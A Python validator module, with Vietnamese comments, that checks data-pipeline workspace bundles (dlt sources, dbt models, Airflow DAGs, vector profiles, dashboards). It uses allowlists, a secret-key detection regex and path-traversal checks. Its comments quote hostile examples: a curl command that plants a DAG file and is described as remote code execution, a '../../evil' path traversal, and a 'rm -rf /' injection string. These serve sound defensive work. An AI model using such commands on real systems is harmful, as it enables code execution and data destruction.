"""Validator — chạy ở bước Plan: lỗi semantic, không thực thi gì."""

from __future__ import annotations

import re
from typing import Any

from .schema import WorkspaceDoc

# defense-in-depth: bundle KHÔNG được chứa secret thật (Task 3 — connection theo tên)
# Match as substring (not word boundary) to catch snake_case: db_password, auth_token, etc.
_SECRET_KEY = re.compile(r"(?i)(password|passwd|secret|token|api_key|private_key)")

_VALID_LAYERS = {"staging", "dwh", "mart"}

# Mọi giá trị sẽ trở thành Python identifier, tên module, hoặc path segment trong
# code compile (metadata.name, metadata.pipeline, DagSpec.dlt_sources[*], dag_id khi
# set tường minh) PHẢI khớp pattern này — chặn cả code injection (identifier lạ) lẫn
# path traversal (vd metadata.name="../../evil" -> sources/<pipeline>/../../evil.py).
NAME_RE = re.compile(r"^[a-z_][a-z0-9_]*$")

# dbt node selector (DagSpec.dbt_selector) được nhúng vào bash_command của BashOperator
# (trong nháy kép) — whitelist này chặn shell metachar ($ ` \ " ' space ; | &) trong khi
# vẫn cho đủ cú pháp selector của dbt: tag:x, +tag:x, model+, path.to.model, a,b, *, @sel.
SELECTOR_RE = re.compile(r"^[A-Za-z0-9_:+.,*@\s-]+$")

# notify_command KHÔNG còn được thực thi qua shell (xem NotifySpec / dag_compiler): nó chỉ
# còn là thông điệp in ra log. Vì vậy allowlist ký tự cũ không còn cần thiết — bản cũ cho
# phép `curl`, mà worker mount ./workspace quyền rw và dag-processor scan build/dags/, nên
# `notify_command: curl -o .../build/dags/x.py http://...` là RCE dù không có metachar nào.
# Luật mới: chỉ chấp nhận dạng `echo <text>`; mọi thứ khác buộc chuyển sang `notify`.
# Vẫn chặn shell metachar dù chuỗi không còn được thực thi — để người viết bundle nhận ra
# ngay rằng field này không phải shell nữa, thay vì âm thầm in ra "'done'; rm -rf /".
NOTIFY_ECHO_RE = re.compile(r"^\s*echo\s+([^;|&`$><\n\r]*)$")


def parse_notify_message(notify_command: str) -> str | None:
    """Trả thông điệp log từ notify_command, hoặc None nếu không hợp lệ.

    Nguồn thật duy nhất cho luật này (dag_compiler import lại, không tự viết bản thứ hai).
    """
    m = NOTIFY_ECHO_RE.match(notify_command or "")
    if not m:
        return None
    return m.group(1).strip().strip("'\"")


def require_valid_selector(value: str) -> None:
    """Backstop cho compiler (như require_valid_name): raise nếu dbt_selector chứa
    ký tự ngoài whitelist — validate_workspace() báo lỗi này sớm ở Plan stage."""
    if not SELECTOR_RE.match(value):
        raise ValueError(f"dbt_selector: {value!r} không hợp lệ — chỉ cho phép [A-Za-z0-9_:+.,*@\\s-]")


def require_valid_name(value: str, field: str) -> None:
    """Backstop dùng lại bởi compiler (app/compiler/*): raise ValueError nếu value
    không phải danh định danh an toàn. validate_workspace() ở dưới là nơi user thấy
    lỗi này sớm (Plan stage); hàm này là lớp phòng thủ thứ hai khi compiler được gọi
    trực tiếp (unit test, hoặc validate_workspace bị bỏ qua)."""
    if not NAME_RE.match(value):
        raise ValueError(
            f"{field}: {value!r} không hợp lệ — chỉ cho phép chữ thường/số/gạch dưới, "
            f"bắt đầu bằng chữ hoặc _ (^[a-z_][a-z0-9_]*$)"
        )


def validate_workspace(ws: WorkspaceDoc, known_connections: set[str] | None = None) -> list[str]:
    """Trả danh sách lỗi semantic (không raise). Rỗng = bundle hợp lệ."""
    errors = list(ws.parse_errors)
    if ws.system is None:
        errors.append("system.yaml missing or invalid")

    # duplicate theo (kind, name) — cùng name khác kind là hợp lệ (diff key = kind:name)
    # + tên/pipeline phải an toàn làm identifier/path segment (Critical 1)
    seen: set[tuple[str, str]] = set()
    for r in ws.resources:
        key = (r.kind, r.metadata.name)
        if key in seen:
            errors.append(f"{r.path}: duplicate {r.kind} name '{r.metadata.name}'")
        seen.add(key)
        if not NAME_RE.match(r.metadata.name):
            errors.append(f"{r.path}: metadata.name '{r.metadata.name}' không hợp lệ — chỉ [a-z_][a-z0-9_]*")

    source_names = {r.metadata.name for r in ws.resources if r.kind == "dlt_source"}
    dbt_model_names = {r.metadata.name for r in ws.resources if r.kind == "dbt_model"}
    source_owner: dict[str, str] = {}
    for r in ws.resources:
        spec = r.spec if isinstance(r.spec, dict) else {}
        if r.kind == "dlt_source":
            dest_table = spec.get("dest_table")
            if dest_table is not None and (not isinstance(dest_table, str) or not NAME_RE.match(dest_table)):
                errors.append(f"{r.path}: dest_table '{dest_table}' không hợp lệ — chỉ [a-z_][a-z0-9_]*")

            tbl = spec.get("table")
            if tbl is not None and (not isinstance(tbl, str) or not NAME_RE.match(tbl)):
                errors.append(f"{r.path}: table '{tbl}' không hợp lệ — chỉ [a-z_][a-z0-9_]*")

            source_type = spec.get("source_type", "sql")
            write_disposition = spec.get("write_disposition", "merge")

            if source_type in ("navision", "mysql", "postgres", "sql"):
                entities = spec.get("entities")
                if entities is not None:
                    if not isinstance(entities, list) or len(entities) == 0:
                        errors.append(f"{r.path}: entities phải là danh sách không rỗng")
                    else:
                        for idx, ent in enumerate(entities):
                            code = ent.get("code") if isinstance(ent, dict) else None
                            conn = ent.get("connection") if isinstance(ent, dict) else None
                            if not code or not NAME_RE.match(str(code)):
                                errors.append(
                                    f"{r.path}: entity[{idx}].code '{code}' không hợp lệ — chỉ [a-z_][a-z0-9_]*"
                                )
                            if not conn:
                                errors.append(f"{r.path}: entity[{idx}] missing connection")
                            elif known_connections is not None and conn not in known_connections:
                                errors.append(f"{r.path}: connection '{conn}' không có trong registry")

                        # Khi có entities và write_disposition == 'merge', primary_key phải chứa entity_col (mặc định _legal_entity)
                        entity_col = spec.get("entity_column") or "_legal_entity"
                        pk = spec.get("primary_key")
                        pk_list = [pk] if isinstance(pk, str) else (pk if isinstance(pk, list) else [])
                        if write_disposition == "merge":
                            if not pk:
                                errors.append(f"{r.path}: write_disposition=merge yêu cầu primary_key")
                            elif entity_col not in pk_list:
                                errors.append(f"{r.path}: multi-entity merge yêu cầu '{entity_col}' trong primary_key")
                else:
                    conn = spec.get("connection")
                    if not conn:
                        errors.append(
                            f"{r.path}: dlt_source missing connection (reference theo tên — secrets không vào bundle)"
                        )
                    elif known_connections is not None and conn not in known_connections:
                        errors.append(f"{r.path}: connection 'unknown' — '{conn}' không có trong registry")

                if not spec.get("table"):
                    errors.append(f"{r.path}: dlt_source missing table")

                if write_disposition == "merge" and not spec.get("primary_key") and not entities:
                    errors.append(
                        f"{r.path}: write_disposition=merge yêu cầu primary_key "
                        f"(nếu không dlt append_fallback -> dữ liệu trùng lặp mỗi lần chạy)"
                    )

                if write_disposition == "replace" and spec.get("incremental_key"):
                    errors.append(
                        f"{r.path}: write_disposition=replace không thể kết hợp với incremental_key "
                        f"(replace sẽ xoá toàn bộ bảng đích và chỉ nạp delta mới, gây mất dữ liệu cũ; "
                        f"hãy đổi write_disposition sang 'append' hoặc 'merge')"
                    )

            elif source_type == "filesystem":
                file_format = spec.get("file_format")
                if not file_format or file_format not in ("csv", "parquet", "jsonl"):
                    # excel đã bỏ: dlt không có reader excel (dùng source_type: python)
                    errors.append(f"{r.path}: filesystem source yêu cầu file_format (csv | parquet | jsonl)")
                file_glob = spec.get("file_glob")
                if not file_glob:
                    errors.append(f"{r.path}: filesystem source missing file_glob")
                else:
                    if file_glob.startswith("/") or ".." in file_glob:
                        errors.append(f"{r.path}: file_glob '{file_glob}' không được là absolute path hoặc chứa '..'")

                if write_disposition == "merge" and not spec.get("primary_key"):
                    errors.append(f"{r.path}: write_disposition=merge yêu cầu primary_key")

            elif source_type == "python":
                code_file = spec.get("code_file")
                if not code_file:
                    errors.append(f"{r.path}: python source missing code_file")
                else:
                    if code_file.startswith("/") or ".." in code_file:
                        errors.append(f"{r.path}: code_file '{code_file}' không được là absolute path hoặc chứa '..'")

            for k in spec:
                if _SECRET_KEY.search(str(k)):
                    errors.extend((f"{r.path}: key nhạy cảm '{k}' trong bundle — dùng connection reference (Task 3)",))
        elif r.kind == "dbt_model":
            if spec.get("layer") not in _VALID_LAYERS:
                errors.append(f"{r.path}: dbt_model layer không hợp lệ: {spec.get('layer')}")
            indexes = spec.get("indexes")
            if indexes is not None:
                if not isinstance(indexes, list):
                    errors.append(f"{r.path}: indexes phải là danh sách")
                else:
                    valid_idx_types = {"btree", "hash", "gin", "gist", "brin"}
                    seen_idx_sigs: set[str] = set()
                    for idx_item in indexes:
                        if not isinstance(idx_item, dict):
                            errors.append(f"{r.path}: index entry phải là dictionary")
                            continue
                        cols = idx_item.get("columns")
                        if (
                            not isinstance(cols, list)
                            or not cols
                            or not all(isinstance(c, str) and c.strip() for c in cols)
                        ):
                            errors.append(f"{r.path}: index columns không được rỗng và phải là danh sách tên cột")
                            continue
                        norm_cols: list[str] = []
                        col_err = False
                        for c in cols:
                            c_clean = c.strip()
                            if not re.match(r"^[a-zA-Z_][a-zA-Z0-9_]{0,62}$", c_clean):
                                errors.append(f"{r.path}: tên cột index '{c_clean}' không hợp lệ (chỉ dùng chữ cái, số, '_')")
                                col_err = True
                                break
                            if c_clean.lower() in norm_cols:
                                errors.append(f"{r.path}: trùng cột '{c_clean}' trong cùng một index")
                                col_err = True
                                break
                            norm_cols.append(c_clean.lower())
                        if col_err:
                            continue
                        idx_type = idx_item.get("type") or "btree"
                        if idx_type not in valid_idx_types:
                            errors.append(
                                f"{r.path}: index type '{idx_type}' không hợp lệ (chỉ btree|hash|gin|gist|brin)"
                            )
                            continue
                        idx_unique = bool(idx_item.get("unique"))
                        if idx_type == "hash" and len(norm_cols) > 1:
                            errors.append(
                                f"{r.path}: PostgreSQL hash index chỉ hỗ trợ 1 cột (dùng btree cho composite index)"
                            )
                        if idx_unique and idx_type != "btree":
                            errors.append(
                                f"{r.path}: PostgreSQL UNIQUE index chỉ hỗ trợ kiểu 'btree' (không hỗ trợ '{idx_type}')"
                            )
                        sig = f"{idx_type}:{'u' if idx_unique else 'n'}:{','.join(norm_cols)}"
                        if sig in seen_idx_sigs:
                            errors.append(f"{r.path}: trùng cấu hình index cho cột ({', '.join(norm_cols)})")
                        else:
                            seen_idx_sigs.add(sig)

            tests = spec.get("tests")
            if tests is not None:
                if not isinstance(tests, dict):
                    errors.append(f"{r.path}: tests phải là dictionary mapping (tên cột -> danh sách tests)")
                else:
                    valid_generic_tests = {
                        "not_null",
                        "unique",
                        "accepted_values",
                        "relationships",
                        "expression_is_true",
                        "dbt_utils.expression_is_true",
                        "at_least_one",
                        "not_constant",
                        "equality",
                        "mutually_exclusive_ranges",
                        "sequential_values",
                    }
                    test_typo_map = {
                        "unqiue": "unique",
                        "uniq": "unique",
                        "not_nul": "not_null",
                        "notnull": "not_null",
                        "non_null": "not_null",
                        "accepted_value": "accepted_values",
                        "accpeted_values": "accepted_values",
                        "relationship": "relationships",
                        "relation": "relationships",
                    }
                    for col_name, test_list in tests.items():
                        if not isinstance(col_name, str) or not col_name.strip():
                            errors.append(f"{r.path}: tên cột trong tests không hợp lệ: '{col_name}'")
                            continue
                        if not isinstance(test_list, list):
                            errors.append(f"{r.path}: tests cho cột '{col_name}' phải là danh sách các test")
                            continue
                        for t in test_list:
                            if isinstance(t, str):
                                t_name = t.strip()
                                if t_name in test_typo_map:
                                    errors.append(
                                        f"{r.path}: generic test '{t_name}' trên cột '{col_name}' sai chính tả — gợi ý: '{test_typo_map[t_name]}'"
                                    )
                                elif t_name not in valid_generic_tests:
                                    errors.append(
                                        f"{r.path}: generic test '{t_name}' trên cột '{col_name}' không hợp lệ hoặc chưa được hỗ trợ"
                                    )
                            elif isinstance(t, dict):
                                if len(t) != 1:
                                    errors.append(
                                        f"{r.path}: test entry dạng dict trên cột '{col_name}' phải có đúng 1 key là tên test"
                                    )
                                    continue
                                t_name, t_cfg = next(iter(t.items()))
                                if t_name in test_typo_map:
                                    errors.append(
                                        f"{r.path}: generic test '{t_name}' trên cột '{col_name}' sai chính tả — gợi ý: '{test_typo_map[t_name]}'"
                                    )
                                    continue
                                if t_name not in valid_generic_tests:
                                    errors.append(
                                        f"{r.path}: generic test '{t_name}' trên cột '{col_name}' không hợp lệ hoặc chưa được hỗ trợ"
                                    )
                                    continue
                                if not isinstance(t_cfg, dict):
                                    errors.append(
                                        f"{r.path}: cấu hình test '{t_name}' trên cột '{col_name}' phải là dictionary"
                                    )
                                    continue
                                raw_args = (
                                    t_cfg.get("arguments")
                                    if ("arguments" in t_cfg and isinstance(t_cfg.get("arguments"), dict))
                                    else t_cfg
                                )
                                actual_args: dict[Any, Any] = raw_args if isinstance(raw_args, dict) else {}
                                if t_name == "accepted_values":
                                    values = actual_args.get("values")
                                    if not isinstance(values, list) or not values:
                                        errors.append(
                                            f"{r.path}: test 'accepted_values' trên cột '{col_name}' yêu cầu argument 'values' là danh sách không rỗng"
                                        )
                                elif t_name == "relationships":
                                    to_model = actual_args.get("to")
                                    field = actual_args.get("field")
                                    if not to_model or not isinstance(to_model, str):
                                        errors.append(
                                            f"{r.path}: test 'relationships' trên cột '{col_name}' yêu cầu argument 'to' (tên model quan hệ)"
                                        )
                                    if not field or not isinstance(field, str):
                                        errors.append(
                                            f"{r.path}: test 'relationships' trên cột '{col_name}' yêu cầu argument 'field' (tên cột quan hệ)"
                                        )
                                elif t_name in ("expression_is_true", "dbt_utils.expression_is_true"):
                                    expr = actual_args.get("expression")
                                    if not expr or not isinstance(expr, str):
                                        errors.append(
                                            f"{r.path}: test '{t_name}' trên cột '{col_name}' yêu cầu argument 'expression' (chuỗi biểu thức SQL)"
                                        )
                            else:
                                errors.append(
                                    f"{r.path}: test entry trên cột '{col_name}' phải là string hoặc dict (nhận được: {type(t).__name__})"
                                )
        elif r.kind == "dbt_seed":
            schema_name = spec.get("schema_name", "dwh")
            if schema_name not in ("dwh", "staging", "mart"):
                errors.append(f"{r.path}: dbt_seed schema_name '{schema_name}' không hợp lệ (chỉ dwh|staging|mart)")
            csv_content = spec.get("csv_content")
            csv_file = spec.get("csv_file")
            if not csv_content and not csv_file:
                errors.append(f"{r.path}: dbt_seed phải có csv_content hoặc csv_file")
        elif r.kind == "dag":
            dag_id = spec.get("dag_id")
            if dag_id and not NAME_RE.match(dag_id):
                errors.append(f"{r.path}: dag_id '{dag_id}' không hợp lệ — chỉ [a-z_][a-z0-9_]*")
            start_date = spec.get("start_date")
            if start_date is not None:
                from datetime import date

                try:
                    date.fromisoformat(str(start_date))
                except (ValueError, TypeError):
                    errors.append(f"{r.path}: start_date '{start_date}' không hợp lệ — yêu cầu định dạng YYYY-MM-DD")
            dlt_srcs = spec.get("dlt_sources", [])
            no_dbt = bool(spec.get("no_dbt", False))
            if not dlt_srcs and no_dbt:
                errors.append(
                    f"{r.path}: DAG must contain at least one dlt ingestion source or dbt transformation task"
                )
            for s in dlt_srcs:
                if s not in source_names:
                    errors.append(f"{r.path}: dag tham chiếu dlt_source '{s}' không tồn tại")
                elif not NAME_RE.match(s):
                    errors.append(f"{r.path}: dlt_sources entry '{s}' không hợp lệ — chỉ [a-z_][a-z0-9_]*")
                elif s in source_owner and source_owner[s] != r.metadata.name:
                    errors.append(f"{r.path}: dlt_source '{s}' đã thuộc DAG khác '{source_owner[s]}'")
                else:
                    source_owner[s] = r.metadata.name
            selector = spec.get("dbt_selector")
            if selector is not None and (not isinstance(selector, str) or not SELECTOR_RE.match(selector)):
                errors.append(f"{r.path}: dbt_selector '{selector}' không hợp lệ — chỉ [A-Za-z0-9_:+.,*@\\s-]")
            refresh_targets = spec.get("refresh_targets", [])
            if not isinstance(refresh_targets, list) or not all(isinstance(t, str) for t in refresh_targets):
                errors.append(f"{r.path}: refresh_targets phải là danh sách tên dbt model")
            else:
                for target in refresh_targets:
                    if target not in dbt_model_names:
                        errors.extend((f"{r.path}: refresh target '{target}' không tồn tại",))
            notify_cmd = spec.get("notify_command")
            if notify_cmd is not None:
                if not isinstance(notify_cmd, str) or len(notify_cmd) > 500:
                    errors.append(f"{r.path}: notify_command phải là chuỗi độ dài <= 500 ký tự")
                elif not NOTIFY_ECHO_RE.match(notify_cmd):
                    errors.append(
                        f"{r.path}: notify_command không còn được chạy qua shell — chỉ chấp nhận "
                        f"dạng `echo <thông điệp>`. Cần gọi webhook thì dùng: "
                        f"notify: {{type: webhook, url: 'https://...', payload: {{...}}}}"
                    )

            notify = spec.get("notify")
            if isinstance(notify, dict):
                n_type = notify.get("type", "log")
                n_url = notify.get("url")
                if n_type == "webhook":
                    if not isinstance(n_url, str) or not n_url.startswith("https://"):
                        errors.append(
                            f"{r.path}: notify.type=webhook yêu cầu url bắt đầu bằng 'https://' (nhận được: {n_url!r})"
                        )
                elif n_type not in ("none", "log"):
                    errors.append(f"{r.path}: notify.type '{n_type}' không hợp lệ (none|log|webhook)")
        elif r.kind == "vector_profile":
            relation = spec.get("relation")
            if not relation or not isinstance(relation, str) or "." not in relation:
                errors.append(f"{r.path}: vector_profile yêu cầu 'relation' dạng 'schema.table'")
            else:
                parts = relation.split(".")
                if len(parts) != 2 or not NAME_RE.match(parts[0]) or not NAME_RE.match(parts[1]):
                    errors.append(
                        f"{r.path}: relation '{relation}' không hợp lệ — yêu cầu 'schema.table' với identifier hợp lệ"
                    )

            content_cols = spec.get("content_columns")
            if not content_cols or not isinstance(content_cols, list) or len(content_cols) == 0:
                errors.append(f"{r.path}: vector_profile yêu cầu ít nhất 1 cột trong 'content_columns'")
            elif any(not isinstance(c, str) or not NAME_RE.match(c) for c in content_cols):
                errors.append(f"{r.path}: 'content_columns' chứa tên cột không hợp lệ")

            emb_col = spec.get("embedding_column", "embedding")
            if not isinstance(emb_col, str) or not NAME_RE.match(emb_col):
                errors.append(f"{r.path}: embedding_column '{emb_col}' không hợp lệ")

            pk = spec.get("primary_key", "id")
            if not isinstance(pk, str) or not pk.strip():
                errors.append(f"{r.path}: primary_key không hợp lệ")

            v_type = spec.get("vector_type", "vector")
            if v_type not in ("vector", "halfvec"):
                errors.append(f"{r.path}: vector_type '{v_type}' không hợp lệ (vector|halfvec)")

            index_spec = spec.get("index") or {}
            idx_method = index_spec.get("method", "hnsw") if isinstance(index_spec, dict) else "hnsw"
            if idx_method not in ("hnsw", "ivfflat", "none"):
                errors.append(f"{r.path}: index.method '{idx_method}' không hợp lệ (hnsw|ivfflat|none)")

            dim = spec.get("dimensions", 1536)
            max_dim = 4000 if v_type == "halfvec" else 2000
            if not isinstance(dim, int) or dim <= 0:
                errors.append(f"{r.path}: dimensions phải là số nguyên dương (nhận {dim})")
            elif idx_method in ("hnsw", "ivfflat") and dim > max_dim:
                errors.append(
                    f"{r.path}: dimensions={dim} vượt quá giới hạn {max_dim} của kiểu '{v_type}' với index '{idx_method}' "
                    f"trên PostgreSQL pgvector. Hãy dùng dimensions <= {max_dim}, đổi vector_type='halfvec' hoặc đặt index.method='none'."
                )

            metric = spec.get("distance_metric", "cosine")
            if metric not in ("cosine", "l2", "ip"):
                errors.append(f"{r.path}: distance_metric '{metric}' không hợp lệ (cosine|l2|ip)")

            mode = spec.get("mode", "inline")
            if mode not in ("inline", "sidecar"):
                errors.append(f"{r.path}: mode '{mode}' không hợp lệ (inline|sidecar)")

            sync_spec = spec.get("sync") or {}
            if isinstance(sync_spec, dict):
                strat = sync_spec.get("strategy", "incremental")
                if strat not in ("manual", "incremental", "full", "pending", "changed"):
                    errors.append(
                        f"{r.path}: sync.strategy '{strat}' không hợp lệ (manual|incremental|full|pending|changed)"
                    )
        elif r.kind == "bi_dashboard":
            engine = spec.get("engine", "metabase")
            if engine not in ("metabase", "superset"):
                errors.append(f"{r.path}: engine '{engine}' không hợp lệ (chỉ metabase|superset)")

            curated = spec.get("curated_models", [])
            if not isinstance(curated, list):
                errors.append(f"{r.path}: curated_models phải là danh sách")
            else:
                for idx, cm in enumerate(curated):
                    if not isinstance(cm, dict):
                        errors.append(f"{r.path}: curated_models[{idx}] phải là dictionary")
                        continue
                    m_ref = cm.get("ref")
                    if not m_ref or not isinstance(m_ref, str):
                        errors.append(f"{r.path}: curated_models[{idx}] missing ref")
                    elif m_ref not in dbt_model_names:
                        errors.append(f"{r.path}: curated_model ref '{m_ref}' không tồn tại trong dbt_models")

            tabs = spec.get("tabs", [])
            if not isinstance(tabs, list):
                errors.append(f"{r.path}: tabs phải là danh sách")
            else:
                card_names_seen: set[str] = set()
                valid_displays = {
                    "scalar",
                    "smartscalar",
                    "table",
                    "bar",
                    "line",
                    "row",
                    "pie",
                    "funnel",
                    "area",
                    "map",
                    "gauge",
                    "pivot",
                }
                ref_pattern = re.compile(r"\{\{\s*ref\(['\"]([a-zA-Z0-9_]+)['\"]\)\s*\}\}")

                for t_idx, tab in enumerate(tabs):
                    if not isinstance(tab, dict):
                        errors.append(f"{r.path}: tabs[{t_idx}] phải là dictionary")
                        continue
                    cards = tab.get("cards", [])
                    if not isinstance(cards, list):
                        errors.append(
                            f"{r.path}: tab '{tab.get('name') or tab.get('title') or t_idx}' cards phải là danh sách"
                        )
                        continue
                    for c_idx, card in enumerate(cards):
                        if not isinstance(card, dict):
                            errors.append(
                                f"{r.path}: tab '{tab.get('name') or t_idx}' cards[{c_idx}] phải là dictionary"
                            )
                            continue
                        c_name = card.get("name")
                        if not c_name or not isinstance(c_name, str):
                            errors.append(
                                f"{r.path}: card tại tab '{tab.get('name') or t_idx}' index {c_idx} missing name"
                            )
                        else:
                            if c_name in card_names_seen:
                                errors.append(f"{r.path}: duplicate card name '{c_name}' in dashboard")
                            card_names_seen.add(c_name)

                        disp = card.get("display")
                        if disp and disp not in valid_displays:
                            errors.append(
                                f"{r.path}: card '{c_name or c_idx}' display '{disp}' không hợp lệ ({'|'.join(sorted(valid_displays))})"
                            )

                        card_ref = card.get("model_ref")
                        if card_ref and card_ref not in dbt_model_names:
                            errors.append(
                                f"{r.path}: card '{c_name or c_idx}' model_ref '{card_ref}' không tồn tại trong dbt_models"
                            )

                        query = card.get("query")
                        if query and isinstance(query, str):
                            refs_in_query = ref_pattern.findall(query)
                            for q_ref in refs_in_query:
                                if q_ref not in dbt_model_names:
                                    errors.extend(
                                        (
                                            f"{r.path}: card '{c_name or c_idx}' query ref '{q_ref}' không tồn tại trong dbt_models",
                                        )
                                    )
    return errors


def collect_workspace_warnings(ws: WorkspaceDoc) -> list[str]:
    """Cảnh báo semantic không chặn Plan/Apply (ví dụ: shared dest_table có nguy cơ overwrite)."""
    warnings: list[str] = []
    dest_map: dict[str, list[dict]] = {}

    for r in ws.resources:
        if r.kind != "dlt_source":
            continue
        spec = r.spec if isinstance(r.spec, dict) else {}
        source_type = spec.get("source_type", "sql")
        name = r.metadata.name
        write_disp = spec.get("write_disposition", "merge")
        pk = spec.get("primary_key")
        pk_norm = sorted([pk] if isinstance(pk, str) else (pk if isinstance(pk, list) else []))

        if source_type == "filesystem":
            file_glob = str(spec.get("file_glob") or "")
            if file_glob.startswith("**") or "processed" in file_glob:
                warnings.append(
                    f"{r.path}: file_glob '{file_glob}' không nên bắt đầu bằng '**' hoặc chứa thư mục 'processed'"
                )
            if write_disp == "append" and not pk:
                warnings.append(
                    f"{r.path}: filesystem source dùng write_disposition='append' không có primary_key — "
                    f"khi nạp lại cùng file có thể gây trùng dòng. Khuyến nghị dùng 'merge' kèm primary_key."
                )

        if source_type == "python":
            tables = spec.get("dest_tables") or [spec.get("dest_table") or name]
        else:
            tables = [spec.get("dest_table") or spec.get("table") or name]

        for t in tables:
            if not t:
                continue
            dest_map.setdefault(t, []).append(
                {
                    "source": name,
                    "write_disposition": write_disp,
                    "primary_key": pk_norm,
                }
            )

    for dest, sources in dest_map.items():
        if len(sources) < 2:
            continue
        src_names = [s["source"] for s in sources]
        has_replace = any(s["write_disposition"] == "replace" for s in sources)
        if has_replace:
            warnings.append(
                f"Bảng đích '{dest}' được dùng chung bởi nhiều sources ({', '.join(src_names)}) và có source dùng write_disposition='replace' (sẽ truncate/ghi đè toàn bộ dữ liệu của source khác mỗi lần chạy)."
            )
        else:
            first_pk = sources[0]["primary_key"]
            pk_mismatch = any(s["primary_key"] != first_pk for s in sources[1:])
            if pk_mismatch:
                details = ", ".join(f"{s['source']}: pk={s['primary_key']}" for s in sources)
                warnings.append(
                    f"Bảng đích '{dest}' được dùng chung bởi nhiều sources ({', '.join(src_names)}) nhưng primary_key không đồng nhất ({details})."
                )

    for r in ws.resources:
        if r.kind == "dbt_model":
            spec = r.spec if isinstance(r.spec, dict) else {}
            indexes = spec.get("indexes")
            layer = spec.get("layer")
            materialized = spec.get("materialized")
            rls = spec.get("rls")
            if indexes and (layer == "staging" or materialized == "view"):
                warnings.append(
                    f"{r.path}: model '{r.metadata.name}' ở layer '{layer}' (view) được cấu hình indexes — "
                    f"PostgreSQL chỉ áp dụng index cho table (layer dwh/mart). Index này sẽ không có hiệu lực."
                )
            if rls and layer == "staging":
                warnings.append(
                    f"{r.path}: model '{r.metadata.name}' ở layer 'staging' (view) được cấu hình RLS — "
                    f"RLS Multi-Entity chỉ nên áp dụng trên table layer dwh/mart phục vụ báo cáo BI."
                )
            tests = spec.get("tests")
            if layer in ("staging", "dwh"):
                if not tests or not isinstance(tests, dict):
                    warnings.append(
                        f"{r.path}: model '{r.metadata.name}' ở layer '{layer}' chưa có data tests nào — "
                        f"khuyến nghị bổ sung 'tests:' (như not_null, unique) để bảo vệ chất lượng dữ liệu."
                    )

    dbt_models_by_rel = {}
    for d in ws.resources:
        if d.kind == "dbt_model":
            m_spec = d.spec if isinstance(d.spec, dict) else {}
            schema = m_spec.get("schema_name") or m_spec.get("layer", "dwh")
            table = m_spec.get("table_name", d.metadata.name)
            mat = m_spec.get("materialized", "view")
            dbt_models_by_rel[f"{schema}.{table}"] = (d.metadata.name, mat)

    for r in ws.resources:
        if r.kind == "vector_profile":
            v_spec = r.spec if isinstance(r.spec, dict) else {}
            rel = v_spec.get("relation")
            mode = v_spec.get("mode", "inline")
            if rel in dbt_models_by_rel and mode == "inline":
                model_name, mat = dbt_models_by_rel[rel]
                if mat in ("table", "view"):
                    warnings.append(
                        f"{r.path}: relation '{rel}' được quản lý bởi dbt model '{model_name}' (materialized: {mat}). "
                        f"dbt rebuild có thể làm mới bảng đích và xóa cột inline embedding. Cân nhắc cấu hình post_hook hoặc dùng mode sidecar."
                    )

    return warnings
